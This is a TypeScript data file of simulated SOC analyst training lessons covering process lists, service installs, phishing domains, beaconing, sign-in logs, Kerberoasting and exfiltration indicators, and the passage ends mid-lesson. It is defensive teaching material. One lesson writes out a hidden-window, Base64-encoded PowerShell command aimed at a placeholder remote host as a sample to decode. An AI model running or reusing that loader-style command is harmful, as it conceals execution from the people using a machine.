// ============================================================
// Academy Live Examples — SOC-101 (36 lessons · L1 Foundations)
// Simulated artifacts aligned to SAL1, BTL1, Security+ & SC-200.
// Lazy-loaded only when a learner opens a SOC-101 lesson.
// ============================================================
import type { LiveExampleMap } from './types'

export const LIVE_EXAMPLES: LiveExampleMap = {
  'm0-01': {
    title: 'Spotting RAM-only vs disk-backed processes',
    format: 'cli',
    source: 'PowerShell · Win11-FIN-04 (SIMULATED)',
    tier: 'L1',
    artifact: `PS C:\\> Get-Process | Select-Object Name, Id, WorkingSet64, Path
Name        Id   WorkingSet64  Path
----        --   ------------  ----
explorer    4112    94208000   C:\\Windows\\explorer.exe
chrome      6208   312451072   C:\\Program Files\\Google\\Chrome\\chrome.exe
upd_helper  7844    48234496   C:\\Users\\k.patel\\AppData\\Local\\Temp\\upd_helper.exe
svchost     1280    28412000   C:\\Windows\\System32\\svchost.exe`,
    spots: [
      { field: 'AppData\\Local\\Temp\\upd_helper.exe', value: 'AppData\\Local\\Temp\\upd_helper.exe', tone: 'signal', why: 'User-writable Temp paths rarely host persistent background helpers; check who dropped it.' },
      { field: 'WorkingSet64', value: '48234496', tone: 'context', why: 'About 46 MB sits in volatile RAM right now — unplugging power erases runtime state.' },
      { field: 'explorer.exe', value: 'C:\\Windows\\explorer.exe', tone: 'normal', why: 'Standard signed Windows shell binary running from its expected System directory.' },
      { field: 'Id 7844', value: '7844', tone: 'pivot', why: 'Use PID 7844 with Get-CimInstance Win32_Process to inspect its parent process and command line.' },
    ],
    steps: [
      'Scan the Path column first — normal OS processes live under System32 or Program Files.',
      'Flag any binary running out of Temp, Downloads, or AppData\\Roaming.',
      'Note that WorkingSet64 is RAM state; capture volatile clues before restarting.',
      'Pivot on PID 7844 to check ParentProcessId, signer, and open TCP sockets.',
    ],
    baseline: 'On healthy finance laptops, Chrome/Teams/Office sit in Program Files and OS services in System32.',
    pivotQuery: { dialect: 'CLI', label: 'Inspect parent PID & command line', query: 'Get-CimInstance Win32_Process -Filter "ProcessId = 7844" | Select-Object Name, ParentProcessId, CommandLine' },
    trap: { myth: 'Rebooting fixes a suspicious process safely.', reality: 'A hard reboot destroys volatile RAM artifacts (network sockets, decrypted strings, unlinked code) while disk persistence restarts it anyway.' },
    takeaway: 'Hardware separates volatile RAM from persistent disk — know which plane dies on reboot before touching power.',
    tryView: { view: 'terminal', label: 'Open SIEM Terminal' },
  },
  'm0-02': {
    title: 'Checking who owns a new Windows service',
    format: 'log',
    source: 'Windows System Log · Event 7045 (SIMULATED)',
    tier: 'L1',
    artifact: `LogName: System | EventID: 7045 | TimeCreated: 2027-01-12T08:14:22Z
Computer: FRT-WS-19.meridianfreight.example
ServiceName: FreightSyncSvc
ImagePath: C:\\ProgramData\\SyncCache\\fsync.exe -svc
ServiceType: user mode service | StartType: auto start
AccountName: LocalSystem`,
    spots: [
      { field: 'ImagePath', value: 'C:\\ProgramData\\SyncCache\\fsync.exe', tone: 'signal', why: 'World-writable ProgramData path paired with LocalSystem privilege warrants signer and ticket checks.' },
      { field: 'StartType', value: 'auto start', tone: 'signal', why: 'Automatic startup means the binary survives reboots as persistence.' },
      { field: 'AccountName', value: 'LocalSystem', tone: 'pivot', why: 'Highest local Windows privilege — check change tickets and file hash immediately.' },
      { field: 'EventID 7045', value: 'EventID: 7045', tone: 'context', why: 'Logged in the System channel by default even if Security Event 4697 auditing is off.' },
    ],
    steps: [
      'Confirm the Event ID (7045 in System) and host name.',
      'Check whether ImagePath lives inside a protected folder or user-writable cache.',
      'Verify StartType (auto start = boot persistence) and AccountName (LocalSystem = full control).',
      'Check IT deployment tickets and verify the Authenticode signature of fsync.exe.',
    ],
    baseline: 'Approved enterprise agents install under Program Files with valid vendor signatures and documented CMDB records.',
    pivotQuery: { dialect: 'CLI', label: 'Query 7045 service installs via Get-WinEvent', query: 'Get-WinEvent -FilterHashtable @{LogName="System";Id=7045} -MaxEvents 20 | Select-Object TimeCreated, Message' },
    trap: { myth: 'Every Event 7045 alert means malware installed.', reality: 'Windows Defender updates, EDR upgrades, and legitimate software installs all log Event 7045 routinely.' },
    takeaway: 'Read Path + StartType + Account + Signer together — service installs are common noise until context fails.',
    tryView: { view: 'triage', label: 'Practice in Alert Triage' },
  },
  'm0-03': {
    title: 'Reading a single HTTP request and DNS lookup',
    format: 'http',
    source: 'Proxy & DNS · corp-proxy-01 (SIMULATED)',
    tier: 'L1',
    artifact: `2027-01-12T09:02:11Z DNS  client=10.24.8.15 qname=login-meridianfreight.example qtype=A rcode=NOERROR ans=203.0.113.42 ttl=60
2027-01-12T09:02:12Z HTTP src=10.24.8.15 dst=203.0.113.42:443 tls=1.3 cert_issuer="Let's Encrypt"
  GET /auth/session?u=r.singh HTTP/1.1
  Host: login-meridianfreight.example
  User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64)`,
    spots: [
      { field: 'login-meridianfreight.example', value: 'login-meridianfreight.example', tone: 'signal', why: 'Lookalike hyphenated external domain mimicking corporate login — NOT a subdomain of meridianfreight.example.' },
      { field: 'ttl=60', value: 'ttl=60', tone: 'pivot', why: 'Short 60-second DNS TTL lets operators rotate hosting IPs rapidly.' },
      { field: 'cert_issuer', value: "Let's Encrypt", tone: 'context', why: 'Free automated TLS certificates encrypt traffic — they never prove who owns the domain.' },
      { field: '203.0.113.42', value: '203.0.113.42', tone: 'pivot', why: 'Pivot across proxy logs to see if any other internal hosts contacted 203.0.113.42.' },
    ],
    steps: [
      'Read the rightmost base domain carefully: login-meridianfreight.example ≠ meridianfreight.example.',
      'Note the destination IP (203.0.113.42) and short TTL.',
      'Ignore the HTTPS padlock as a trust signal — phishing kits routinely use valid TLS.',
      'Search proxy logs for POST requests to the same host to confirm whether credentials were submitted.',
    ],
    baseline: 'Corporate SSO logins resolve strictly to approved identity provider domains (login.microsoftonline.com).',
    pivotQuery: { dialect: 'SPL', label: 'Find all hosts hitting the lookalike domain', query: 'index=proxy host="login-meridianfreight.example" | stats count values(method) by src_ip, user' },
    trap: { myth: 'HTTPS / valid TLS cert means the website is safe.', reality: 'TLS only proves the pipe is encrypted to the server holding that domain cert — attackers get free certs in seconds.' },
    takeaway: 'Check the base domain from right to left, and never confuse encryption (HTTPS) with legitimacy.',
    tryView: { view: 'network', label: 'Inspect in Network view' },
  },
  'm0-04': {
    title: 'Reading a connection list: scan vs beacon',
    format: 'table',
    source: 'Firewall Flow Table · fw-edge-01 (SIMULATED)',
    tier: 'L1',
    artifact: `TIME_UTC              SRC_IP       DST_IP        DPORT  PROTO  BYTES_OUT  NOTE
2027-01-12T10:00:02Z  10.24.9.14   203.0.113.88  443    TCP    1240       session_1
2027-01-12T10:01:03Z  10.24.9.14   203.0.113.88  443    TCP    1236       session_2
2027-01-12T10:02:01Z  10.24.9.14   203.0.113.88  443    TCP    1248       session_3
2027-01-12T10:03:02Z  10.24.9.14   203.0.113.88  443    TCP    1242       session_4
2027-01-12T10:03:19Z  10.24.9.50   10.24.12.5    22     TCP    64         SYN_only`,
    spots: [
      { field: '60s ± 1s interval', value: '203.0.113.88', tone: 'signal', why: 'Four identical-sized outbound TLS flows spaced ~60 seconds apart match machine-timed beaconing.' },
      { field: 'BYTES_OUT ~1240', value: '1240', tone: 'context', why: 'Consistent small heartbeat payloads indicate polling — verify owning process before calling C2.' },
      { field: 'SYN_only port 22', value: 'SYN_only', tone: 'pivot', why: 'A single unanswered SYN could be a stray admin check; a sweep across 20+ IPs indicates scanning.' },
      { field: '10.24.9.14', value: '10.24.9.14', tone: 'pivot', why: 'Map this internal IP via DHCP/EDR to the exact host and process owning the socket.' },
    ],
    steps: [
      'Separate internal-to-external recurring flows from single one-off probes.',
      'Calculate interval spacing: 10:00:02 → 10:01:03 → 10:02:01 → 10:03:02 = ~60s cadence.',
      'Remember legitimate collectors (NTP, EDR, monitoring) also beacon steadily.',
      'Resolve the owning local process on 10.24.9.14 before escalating.',
    ],
    baseline: 'Human browsing bursts irregularly with variable packet sizes; monitoring agents beacon with signed processes to approved SaaS.',
    pivotQuery: { dialect: 'KQL', label: 'Measure outbound connection cadence', query: 'DeviceNetworkEvents | where RemoteIP == "203.0.113.88" | summarize count(), make_list(Timestamp) by DeviceName, InitiatingProcessFileName' },
    trap: { myth: 'Every periodic 60-second outbound connection is C2.', reality: 'Telemetry agents, OpenTelemetry, MDM check-ins, and EDR heartbeats all tick on exact intervals — always identify the binary and destination owner.' },
    takeaway: 'Beacons show steady timing to one host; scans fan out across many ports or hosts quickly.',
    tryView: { view: 'network', label: 'Explore flows in Network' },
  },
  'm0-05': {
    title: 'Separating authentication from authorization',
    format: 'json',
    source: 'Entra ID Sign-in Log (SIMULATED)',
    tier: 'L1',
    artifact: `{
  "time": "2027-01-12T11:15:04Z",
  "userPrincipalName": "a.mehta@meridianfreight.example",
  "appDisplayName": "Finance Treasury Portal",
  "ipAddress": "198.51.100.24",
  "authenticationRequirement": "multiFactorAuthentication",
  "status": { "errorCode": 53003, "failureReason": "Blocked by Conditional Access" },
  "conditionalAccessStatus": "failure"
}`,
    spots: [
      { field: 'errorCode 53003', value: '53003', tone: 'signal', why: 'User authenticated credentials/MFA, then Conditional Access DENIED access (authorization block).' },
      { field: '198.51.100.24', value: '198.51.100.24', tone: 'pivot', why: 'Check ASN/geo and compare against this user’s 30-day normal sign-in IP history.' },
      { field: 'multiFactorAuthentication', value: 'multiFactorAuthentication', tone: 'context', why: 'MFA was required — inspect whether MFA succeeded or triggered a prompt fatigue burst.' },
      { field: 'Finance Treasury Portal', value: 'Finance Treasury Portal', tone: 'pivot', why: 'High-sensitivity target app raises priority even when the single attempt was blocked.' },
    ],
    steps: [
      'Distinguish who (authentication passed?) from may (authorization/CA allowed?).',
      'Decode errorCode 53003: Conditional Access policy blocked the session.',
      'Check if a follow-up errorCode 0 (success) occurred from the same IP or another app.',
      'Verify with a.mehta out-of-band if the IP/ASN is unfamiliar.',
    ],
    baseline: 'Normal remote sign-ins return errorCode 0 from corporate VPN or known home ISP with compliant device claims.',
    pivotQuery: { dialect: 'KQL', label: 'Check same IP across all users', query: 'SigninLogs | where IPAddress == "198.51.100.24" | project TimeGenerated, UserPrincipalName, AppDisplayName, ResultType, ConditionalAccessStatus' },
    trap: { myth: 'A blocked Conditional Access sign-in means the password is still safe.', reality: 'If CA blocked an attempt *after* password verification succeeded, the attacker already knows the password — confirm MFA & rotate if compromised.' },
    takeaway: 'Authentication proves identity; authorization (CA/RBAC) decides access — a block after password entry still exposes credential risk.',
    tryView: { view: 'triage', label: 'Triage identity alerts' },
  },
  'm0-06': {
    title: 'Decoding an unfamiliar PowerShell command safely',
    format: 'cli',
    source: 'Windows PowerShell 4104 (SIMULATED)',
    tier: 'L1',
    artifact: `powershell.exe -NoP -NonI -W Hidden -Enc UwB0AGEAcgB0AC0AUAByAG8AYwBlAHMAcwAgACIAaAB0AHQAcABzADoALwAvAHIAZQBtAG8AdABlAC4AZQB4AGEAbQBwAGwAZQAiAA==
# Read-only safe decode (DO NOT execute):
# CyberChef "From Base64" -> "Decode text (UTF-16LE)"`,
    spots: [
      { field: '-W Hidden', value: '-W Hidden', tone: 'signal', why: 'Hiding the console window keeps users from noticing the script running.' },
      { field: '-Enc', value: '-Enc', tone: 'signal', why: 'Base64 UTF-16LE encoding obscures intent from casual reading; always decode statically.' },
      { field: 'NoP -NonI', value: '-NoP -NonI', tone: 'context', why: 'Common in BOTH admin automation and malicious loaders — context decides.' },
      { field: 'UTF-16LE decode', value: 'UTF-16LE', tone: 'pivot', why: 'PowerShell -EncodedCommand uses UTF-16LE, so plain ASCII Base64 leaves null-byte spacing.' },
    ],
    steps: [
      'NEVER execute an unknown encoded string on your workstation.',
      'Copy the Base64 blob into CyberChef (offline) → From Base64 → Decode text (UTF-16LE).',
      'Read the decoded URL, file path, or cmdlet without clicking or curling live.',
      'Check parent process (WINWORD.EXE, explorer.exe, vs SCCM/Intune).',
    ],
    baseline: 'IT management tools occasionally pass -NoP -NonI, rarely paired with hidden user-desktop invocation from Office apps.',
    pivotQuery: { dialect: 'CLI', label: 'Decode safely in PowerShell without executing', query: '[Text.Encoding]::Unicode.GetString([Convert]::FromBase64String("<BASE64_HERE>"))' },
    trap: { myth: 'Decoding with -Enc means it is guaranteed malware.', reality: 'Enterprise backup and MDM scripts encode arguments to avoid quoting bugs — always decode first to see what it actually runs.' },
    takeaway: 'Decode statically with CyberChef (UTF-16LE); judge by decoded behavior and parent process, not flags alone.',
    tryView: { view: 'terminal', label: 'Try safe analysis in Terminal' },
  },
  'm0-07': {
    title: 'Separating threat, vulnerability, and control',
    format: 'json',
    source: 'SOC Risk Context Record (SIMULATED)',
    tier: 'L1',
    artifact: `{
  "asset": "vpn-gw-01.meridianfreight.example",
  "cve": "CVE-2026-41209",
  "cvss": 9.8,
  "kev_listed": true,
  "exposure": "internet-facing",
  "compensating_control": "allowlist_vpn_disabled",
  "observed_probes_24h": 418
}`,
    spots: [
      { field: 'kev_listed: true', value: 'true', tone: 'signal', why: 'Vulnerability has confirmed exploitation in the wild — raises urgency past raw CVSS.' },
      { field: 'internet-facing', value: 'internet-facing', tone: 'signal', why: 'Reachable directly by external threat actors with zero internal pivot needed.' },
      { field: 'observed_probes_24h', value: '418', tone: 'pivot', why: 'Correlate probe IPs against successful auth/VPN session logs to confirm no compromise.' },
      { field: 'compensating_control', value: 'allowlist_vpn_disabled', tone: 'normal', why: 'Note active controls honestly, yet verify whether the control actually blocks this CVE path.' },
    ],
    steps: [
      'Map the four words cleanly: Actor (external scanner) → Threat (exploit probe) → Vulnerability (CVE-2026-41209) → Control (WAF/patch).',
      'Combine CVSS + KEV + internet exposure to rank risk, never CVSS alone.',
      'Search auth/edge logs to verify if any of the 418 probes returned HTTP 200 or spawned sessions.',
      'Escalate patching and retain compensating controls until verified patched.',
    ],
    baseline: 'Unexposed internal dev servers without KEV listing sit below internet-facing KEV assets.',
    pivotQuery: { dialect: 'SPL', label: 'Check probes that succeeded', query: 'index=vpn dest="vpn-gw-01" status>=200 status<300 | stats count by src_ip, uri_path' },
    trap: { myth: 'A CVSS 9.8 on an isolated lab box is more urgent than CVSS 7.5 on a public VPN.', reality: 'Exposure + exploitability (KEV/EPSS) + business criticality drive real risk.' },
    takeaway: 'Unusual or high-CVSS is not automatically an incident — combine exposure, active exploitation, and control state.',
    tryView: { view: 'vulns', label: 'Open Vulnerabilities view' },
  },
  'm0-08': {
    title: 'From raw log line → alert → incident → IOC',
    format: 'log',
    source: 'SIEM Ingestion Pipeline (SIMULATED)',
    tier: 'L1',
    artifact: `RAW_EVENT: 2027-01-12T12:04:11Z host=FIN-09 user=d.chen event=4625 src=198.51.100.77 logonType=3
RAW_EVENT: 2027-01-12T12:04:12Z host=FIN-09 user=d.chen event=4625 src=198.51.100.77 logonType=3
ALERT:     id=ALT-9914 rule="AUTH-FAIL-BURST" sev=Medium count=42 window=60s
IOC_NOTE:  ip=198.51.100.77 (TTL short — shared VPS; pair with behavior!)`,
    spots: [
      { field: 'event=4625', value: 'event=4625', tone: 'context', why: 'Individual failed logon events are raw telemetry — thousands happen daily.' },
      { field: 'rule=AUTH-FAIL-BURST', value: 'AUTH-FAIL-BURST', tone: 'signal', why: 'Alert fires when correlation crosses a threshold (42 fails in 60s).' },
      { field: '198.51.100.77', value: '198.51.100.77', tone: 'pivot', why: 'IOC candidate — verify if any 4624 success followed across ANY account.' },
      { field: 'logonType=3', value: 'logonType=3', tone: 'context', why: 'Network logon (SMB/WinRM/RPC) — not someone physically typing at a keyboard.' },
    ],
    steps: [
      'Trace the hierarchy: raw Event → correlated Alert → validated Incident (only if real impact).',
      'Check whether 4625 failures ended in a 4624 success from 198.51.100.77.',
      'Note that IPs are low-durability IOCs; document the spray behavior (TTP) alongside.',
      'Keep raw timestamps in UTC when writing the ticket.',
    ],
    baseline: 'Expired cached passwords create 3–5 Type 3 failures per minute on a single user, usually from internal corporate IPs.',
    pivotQuery: { dialect: 'KQL', label: 'Check for successful logon after burst', query: 'SecurityEvent | where IpAddress == "198.51.100.77" and EventID in (4624, 4625) | summarize count() by EventID, Account' },
    trap: { myth: 'Every alert in the queue is a confirmed security incident.', reality: 'Most alerts are triage leads — an incident is declared only after evidence confirms unauthorized access or risk.' },
    takeaway: 'Events feed alerts; only validated threat activity becomes an incident — always hunt past the alert window for success.',
    tryView: { view: 'triage', label: 'Work the Triage Queue' },
  },
  'l1-01': {
    title: 'Reading SOC shift KPIs honestly',
    format: 'table',
    source: 'SOC Operations Dashboard (SIMULATED)',
    tier: 'L1',
    artifact: `METRIC          THIS_WEEK   TARGET   NOTE
MTTD (median)   6m 14s      < 15m    alert generation to analyst open
MTTA (median)   4m 02s      < 10m    open to first triage note
MTTR (P1)       41m         < 60m    confirmed containment
FP Closure %    68%         < 50%    driven by 2 noisy DNS rules
Escalation Rej  19%         < 10%    missing host/user/UTC context`,
    spots: [
      { field: 'FP Closure % 68%', value: '68%', tone: 'signal', why: 'High false-positive volume burns L1 attention and drives alert fatigue — send rule candidates to Detection Engineering.' },
      { field: 'Escalation Rej 19%', value: '19%', tone: 'signal', why: 'Nearly 1 in 5 escalations bounced back for missing basic WHO/WHAT/WHEN/WHERE evidence.' },
      { field: 'MTTA 4m 02s', value: '4m 02s', tone: 'normal', why: 'Fast acknowledgement meets SLA targets — pair speed with quality.' },
      { field: '2 noisy DNS rules', value: '2 noisy DNS rules', tone: 'pivot', why: 'Tune the top 2 offenders instead of lowering alert sensitivity globally.' },
    ],
    steps: [
      'Separate speed metrics (MTTD/MTTA) from quality metrics (escalation rejection rate).',
      'Identify the root cause of 68% FP closure before blaming analysts.',
      'Check if fast MTTA hides shallow "rubber-stamp" closures.',
      'Feed tuning requests with concrete rule IDs and benign examples to DET engineers.',
    ],
    baseline: 'Healthy SOCs balance <10m MTTA with <10% L2 rejection rate and active monthly rule tuning.',
    pivotQuery: { dialect: 'SPL', label: 'Rank top noisy alert rules', query: 'index=soc_alerts disposition="FP" | stats count by rule_name | sort -count | head 10' },
    trap: { myth: 'Closing alerts in 30 seconds proves a SOC analyst is performing well.', reality: 'Ultra-fast closures spike missed true positives — defensible evidence beats raw click speed.' },
    takeaway: 'Good SOC metrics track speed AND accuracy together — tune noisy rules instead of skimming alerts.',
    tryView: { view: 'dashboard', label: 'View Command Dashboard' },
  },
  'l1-02': {
    title: 'Choosing the right tier handoff (L1 → L2 → L3)',
    format: 'json',
    source: 'Case Escalation Package · INC-4410 (SIMULATED)',
    tier: 'L1',
    artifact: `{
  "tier_from": "L1",
  "tier_to": "L2",
  "summary": "Suspected AiTM sign-in from 198.51.100.91 with MFA bypass and new InboxRule",
  "observed": ["Entra errorCode=0 from unseen ASN", "Purview New-InboxRule 'ArchiveInvoices'"],
  "unknowns": ["Whether OAuth apps were consented", "Other impacted mailboxes"],
  "l3_trigger": "Not yet — no confirmed kernel tampering or multi-host lateral pivot"
}`,
    spots: [
      { field: 'observed', value: 'New-InboxRule', tone: 'signal', why: 'Concrete cross-plane signal (Entra + Purview) justifying L2 escalation.' },
      { field: 'unknowns', value: 'unknowns', tone: 'context', why: 'Naming gaps explicitly lets L2 start pivoting immediately without redoing L1 checks.' },
      { field: 'l3_trigger', value: 'no confirmed kernel tampering', tone: 'normal', why: 'Reserve L3/DFIR for deep hunting, malware RE, memory forensics, and major-incident command.' },
      { field: '198.51.100.91', value: '198.51.100.91', tone: 'pivot', why: 'L2 pivots this IP across all tenant users and mailbox audit logs.' },
    ],
    steps: [
      'State verdict hypothesis clearly in one sentence.',
      'List Observed facts separately from Unknowns.',
      'Attach UTC timestamps, entity IDs, and queries already run.',
      'Route to L2 for validation/scoping — engage L3 if forensics, hunting, or threat-actor tracking is required.',
    ],
    baseline: 'L1 triages and packages clean evidence; L2 validates/scopes/contains; L3 hunts, reverses, and engineers detections.',
    pivotQuery: { dialect: 'KQL', label: 'Scope IP across tenant sign-ins', query: 'SigninLogs | where IPAddress == "198.51.100.91" | summarize dcount(UserPrincipalName), make_set(UserPrincipalName) by ResultType' },
    trap: { myth: 'Escalate every suspicious alert with a one-word note: "Please check".', reality: 'Empty escalations waste the entire response SLA; L1 owns initial enrichment and crisp unknowns.' },
    takeaway: 'Clean L1 → L2 handoffs separate facts from gaps so responders spend zero minutes repeating work.',
    tryView: { view: 'incidents', label: 'Review Incidents Queue' },
  },
  'l1-16': {
    title: 'Mapping an alert to CIA, AAA, and control type',
    format: 'json',
    source: 'Ticket Enrichment Note (SIMULATED)',
    tier: 'L1',
    artifact: `{
  "event": "Backup service deleted S3 snapshot vault; MFA was disabled on svc-backup",
  "cia_impact": ["Integrity", "Availability"],
  "aaa_gap": "Authentication (missing MFA) + Accounting (no alert on DeleteBackupVault)",
  "control_needed": "Preventive: SCP explicit Deny + Vault Lock | Detective: CloudTrail alarm"
}`,
    spots: [
      { field: 'Integrity + Availability', value: 'Availability', tone: 'signal', why: 'Deleting recovery backups destroys recoverability during ransomware events.' },
      { field: 'missing MFA', value: 'missing MFA', tone: 'signal', why: 'AAA Authentication weakness allowed credential-only execution.' },
      { field: 'SCP explicit Deny', value: 'SCP explicit Deny', tone: 'pivot', why: 'Strongest preventive guardrail — even an IAM Admin cannot override an Org SCP Deny.' },
      { field: 'CloudTrail alarm', value: 'CloudTrail alarm', tone: 'context', why: 'Detective control backs up preventive controls in case of policy drift.' },
    ],
    steps: [
      'Name which CIA leg(s) are at risk — Confidentiality is NOT the only one.',
      'Pinpoint the AAA failure (AuthN, AuthZ, or Accounting/logging).',
      'Recommend balanced preventive + detective + corrective controls.',
      'Write a single plain-English risk sentence into the ticket.',
    ],
    baseline: 'Defense in depth layers IAM MFA, SCP guardrails, immutable backups, and real-time CloudTrail detection.',
    pivotQuery: { dialect: 'SPL', label: 'Search backup deletions in CloudTrail', query: 'index=cloudtrail eventName IN ("DeleteBackupVault","DeleteRecoveryPoint","DeleteSnapshot") | table _time, userIdentity.arn, sourceIPAddress, errorCode' },
    trap: { myth: 'A ransomware event is only an Availability problem.', reality: 'Modern double-extortion attacks hit Confidentiality (exfiltration), Integrity, AND Availability simultaneously.' },
    takeaway: 'Every ticket reads clearer when it names the CIA impact, AAA gap, and layered control fix.',
    tryView: { view: 'frameworks', label: 'Explore Frameworks' },
  },
  'l1-17': {
    title: 'Distinguishing attack surface from attack vector',
    format: 'table',
    source: 'External Exposure Inventory (SIMULATED)',
    tier: 'L1',
    artifact: `ASSET                 SURFACE               VECTOR                  MONITORED?
owa.meridianfreight   Exposed web portal    Password spray / AiTM   Yes (Entra + WAF)
dev-git-02 (public)   Forgotten CI runner   Stolen token / PPE      NO (shadow IT)
vpn-eu-01             SSL VPN appliance     Unpatched CVE / brute   Yes (Syslog + EDR)`,
    spots: [
      { field: 'dev-git-02 (shadow IT)', value: 'NO (shadow IT)', tone: 'signal', why: 'Unmonitored public asset gives attackers a free blind spot.' },
      { field: 'attack vector', value: 'Stolen token / PPE', tone: 'pivot', why: 'Surface is the door (public CI runner); vector is the method (token theft or pipeline poisoning).' },
      { field: 'owa.meridianfreight', value: 'Yes (Entra + WAF)', tone: 'normal', why: 'Known exposed surface backed by active logging and WAF controls.' },
      { field: 'vpn-eu-01', value: 'SSL VPN appliance', tone: 'context', why: 'High-value boundary surface — keep patch telemetry and auth logs prioritized.' },
    ],
    steps: [
      'Separate the Surface (asset/interface exposed) from the Vector (technique crossing it).',
      'Spot unmonitored assets first — defenders must guard every door, attackers only need one.',
      'Check ownership and onboarding status for dev-git-02.',
      'Propose closing unnecessary exposure before writing reactive alerts.',
    ],
    baseline: 'Every internet-facing service has an owner, patch SLA, and ingested telemetry in the SIEM.',
    pivotQuery: { dialect: 'CLI', label: 'Check active external listeners on host', query: 'ss -tulnp | grep -v "127.0.0.1"' },
    trap: { myth: 'Blocking known attacker IPs closes an attack surface.', reality: 'IPs rotate hourly; removing unnecessary exposure or onboarding telemetry fixes the real asymmetry.' },
    takeaway: 'Surface is where attackers can reach; vector is how they get in — close blind spots first.',
    tryView: { view: 'vulns', label: 'Audit Exposure in Vulns' },
  },
  'l1-03': {
    title: 'Spotting NAT & DHCP clues to trace a real host',
    format: 'log',
    source: 'NAT + DHCP Lease Logs (SIMULATED)',
    tier: 'L1',
    artifact: `2027-01-12T13:10:04Z FW-NAT   src=10.24.18.41:51422 -> xlate=198.51.100.5:40812 -> dst=203.0.113.99:443
2027-01-12T11:00:00Z DHCP     ACK ip=10.24.18.41 mac=aa:bb:cc:14:22:09 host=LPT-SALES-07 lease=4h
2027-01-12T15:02:11Z DHCP     ACK ip=10.24.18.41 mac=aa:bb:cc:99:11:44 host=LPT-OPS-22 lease=4h`,
    spots: [
      { field: 'xlate=198.51.100.5:40812', value: '198.51.100.5:40812', tone: 'context', why: 'External firewall only sees the shared NAT IP — match the ephemeral source port and timestamp.' },
      { field: 'LPT-SALES-07', value: 'LPT-SALES-07', tone: 'signal', why: 'At 13:10Z, 10.24.18.41 belonged to LPT-SALES-07 (lease 11:00–15:00Z).' },
      { field: 'LPT-OPS-22', value: 'LPT-OPS-22', tone: 'normal', why: 'Later lease at 15:02Z reassigned the IP — blaming LPT-OPS-22 would isolate the WRONG laptop!' },
      { field: '443 TCP', value: '203.0.113.99:443', tone: 'pivot', why: 'Pivot on dst=203.0.113.99 with NAT source port 40812 to pull TLS SNI/proxy logs.' },
    ],
    steps: [
      'Start with the event UTC timestamp (13:10:04Z).',
      'Translate public NAT IP + source port (40812) back to RFC 1918 IP (10.24.18.41).',
      'Look up the DHCP lease ACTIVE at 13:10:04Z — not the current lease hours later.',
      'Confirm host identity via EDR hostname/MAC before isolating.',
    ],
    baseline: 'DHCP leases recycle every 4–24 hours; querying current DNS/ARP gives the wrong endpoint half the time.',
    pivotQuery: { dialect: 'SPL', label: 'Find active DHCP lease at exact time', query: 'index=dhcp ip="10.24.18.41" earliest="01/12/2027:09:00:00" latest="01/12/2027:14:00:00" | table _time, mac, hostname' },
    trap: { myth: 'Ping/nslookup the IP right now to find the infected laptop.', reality: 'By the time you triage an alert, DHCP has often reassigned that IP to a completely innocent employee.' },
    takeaway: 'Always join NAT port + exact UTC timestamp → historical DHCP lease before naming a host.',
    tryView: { view: 'network', label: 'Open Network view' },
  },
  'l1-04': {
    title: 'Reading a firewall log line against normal baselines',
    format: 'log',
    source: 'Perimeter NGFW · fw-dmz-01 (SIMULATED)',
    tier: 'L1',
    artifact: `action=ALLOW proto=TCP src=10.24.5.12 sport=53910 dst=203.0.113.15 dport=443 sent=84210000 rcvd=41200 dur=184s app=ssl rule="Allow-Corp-Egress"
action=ALLOW proto=TCP src=10.24.5.12 sport=53911 dst=192.0.2.20  dport=443 sent=4820     rcvd=68900 dur=4s   app=windows-update rule="Allow-Corp-Egress"`,
    spots: [
      { field: 'sent=84210000 vs rcvd=41200', value: '84210000', tone: 'signal', why: '~84 MB pushed OUT vs 41 KB received — extreme upload asymmetry merits immediate process check.' },
      { field: 'windows-update', value: 'windows-update', tone: 'normal', why: 'High inbound bytes from Microsoft Update endpoints is normal workstation behavior.' },
      { field: '203.0.113.15', value: '203.0.113.15', tone: 'pivot', why: 'Check proxy SNI/category — is this an approved cloud backup tool or unknown storage host?' },
      { field: 'dur=184s', value: '184s', tone: 'context', why: '3-minute sustained outbound stream indicates bulk upload rather than brief API POST.' },
    ],
    steps: [
      'Compare sent vs rcvd byte ratio — normal browsing pulls far more than it pushes.',
      'Separate known system destinations (Windows Update) from unknown raw IPs.',
      'Check the local process on 10.24.5.12 (browser? rclone? OneDrive? zip?).',
      'Check whether an approved large-file transfer ticket exists before escalating.',
    ],
    baseline: 'Standard office egress runs ~1:10 sent:received unless running approved backups, Git pushes, or video calls.',
    pivotQuery: { dialect: 'KQL', label: 'Find upload-heavy processes on host', query: 'DeviceNetworkEvents | where RemoteIP == "203.0.113.15" | project Timestamp, DeviceName, InitiatingProcessFileName, InitiatingProcessCommandLine, RemoteUrl' },
    trap: { myth: 'Port 443 ALLOW means traffic is safe web browsing.', reality: 'Attackers exfiltrate archives and run C2 over allowed TCP/443 — direction, volume ratio, and owning binary tell the real story.' },
    takeaway: 'In firewall logs, upload-to-download ratio catches exfil faster than port numbers ever will.',
    tryView: { view: 'network', label: 'Check Firewall flows' },
  },
  'l1-18': {
    title: 'Kerberos vs NTLM and key AD Event IDs',
    format: 'log',
    source: 'Domain Controller · DC-01 Security Log (SIMULATED)',
    tier: 'L1',
    artifact: `EventID=4769 Time=2027-01-12T14:11:02Z TargetUserName=m.lopez ServiceName=svc_sql_prod TicketEncryptionType=0x17 ClientIP=10.24.8.71
EventID=4769 Time=2027-01-12T14:11:03Z TargetUserName=m.lopez ServiceName=svc_erp_ro   TicketEncryptionType=0x17 ClientIP=10.24.8.71
EventID=4769 Time=2027-01-12T14:11:03Z TargetUserName=m.lopez ServiceName=svc_backup   TicketEncryptionType=0x17 ClientIP=10.24.8.71`,
    spots: [
      { field: 'TicketEncryptionType=0x17', value: '0x17', tone: 'signal', why: '0x17 is weak RC4-HMAC — classic Kerberoasting indicator when requested in a burst for service SPNs.' },
      { field: 'EventID=4769', value: '4769', tone: 'context', why: 'Kerberos Service Ticket (TGS) requested — normal individually, suspicious in cross-SPN RC4 bursts.' },
      { field: 'svc_sql_prod / svc_erp_ro', value: 'svc_sql_prod', tone: 'signal', why: 'One non-admin user grabbing multiple unrelated service tickets in 1 second.' },
      { field: '10.24.8.71', value: '10.24.8.71', tone: 'pivot', why: 'Inspect LDAP queries and PowerShell/Rubeus execution on 10.24.8.71.' },
    ],
    steps: [
      'Recognize Event 4769 (TGS request) and encryption type 0x17 (RC4) vs 0x12 (AES256).',
      'Spot the burst: 3 different service accounts requested within 2 seconds by one workstation user.',
      'Check LDAP logs for (servicePrincipalName=*) enumeration just prior.',
